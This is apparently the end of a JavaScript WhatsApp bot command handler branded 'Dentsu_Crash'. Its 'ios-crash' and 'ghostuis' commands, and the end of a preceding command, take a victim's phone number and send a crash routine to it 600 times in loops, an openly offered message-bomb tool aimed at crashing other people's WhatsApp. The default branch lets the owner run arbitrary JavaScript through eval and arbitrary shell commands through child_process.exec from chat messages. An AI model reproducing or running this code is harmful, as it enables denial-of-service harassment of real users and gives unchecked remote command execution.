╰─────────────────❍

© *⚰️⃟ ⃟D҇e҇n҇t҇s҇u҇_C҇r҇a҇s҇h҇҇⃝♞*`)

await doneress();

    for (let i = 0; i < 100; i++) {

await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);

}
}
break       

case "ios-crash": {
   if (!isCreator) return reply('❌ 𝘖𝘯𝘭𝘺 𝘗𝘳𝘦𝘮𝘪𝘶𝘮 𝘰𝘳 𝘖𝘸𝘯 𝘊𝘢𝘯 𝘶𝘴𝘦 𝘪𝘵')
   if (!text) return reply(`* Wrong Format ❌*\nExample : ${command} 242xxx`)

   let pepec = args[0].replace(/[^0-9]/g, "")
   let target = pepec + '@s.whatsapp.net'
   
   reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇҇🩸..._
╰─────────────────❍

© *⚰️⃟ ⃟D҇e҇n҇t҇s҇u҇_C҇r҇a҇s҇h҇҇⃝♞*`)

await doneress();

    for (let i = 0; i < 100; i++) {

await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
}
}
break       

case "ghostuis": {
   if (!isCreator) return reply('❌ 𝘖𝘯𝘭𝘺 𝘗𝘳𝘦𝘮𝘪𝘶𝘮 𝘰𝘳 𝘖𝘸𝘯 𝘊𝘢𝘯 𝘶𝘴𝘦 𝘪𝘵')
   if (!text) return reply(`* Wrong Format ❌*\nExample : ${command} 242xxx`)

   let pepec = args[0].replace(/[^0-9]/g, "")
   let target = pepec + '@s.whatsapp.net'
   
   reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇҇🩸..._
╰─────────────────❍

© *⚰️⃟ ⃟D҇e҇n҇t҇s҇u҇_C҇r҇a҇s҇h҇҇⃝♞*`)

await doneress();

    for (let i = 0; i < 100; i++) {

await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
}
}
break      
// 🔹  commencement de tout =====================


default:
if (body.startsWith('<')) {
if (!isCreator) return;
function Return(sul) {
const sat = JSON.stringify(sul, null, 2)
let bang = util.format(sat)
if (sat == undefined) {
bang = util.format(sul)}
return m.reply(bang)}
try {
m.reply(util.format(eval(`(async () => { return ${body.slice(3)} })()`)))
} catch (e) {
m.reply(String(e))}}
if (body.startsWith('>')) {
if (!isCreator) return;
try {
let evaled = await eval(body.slice(2))
if (typeof evaled !== 'string') evaled = require('util').inspect(evaled)
await m.reply(evaled)
} catch (err) {
await m.reply(String(err))
}
}
if (body.startsWith('®')) {
if (!isCreator) return;
require("child_process").exec(body.slice(2), (err, stdout) => {
if (err) return m.reply(`${err}`)
if (stdout) return m.reply(stdout)
})
}
}
} catch (err) {
console.log(require("util").format(err));
}
}
let file = require.resolve(__filename)
require('fs').watchFile(file, () => {
require('fs').unwatchFile(file)
console.log('\x1b[0;32m'+__filename+' \x1b[1;32mupdated!\x1b[0m')
delete require.cache[file]
require(file)
})
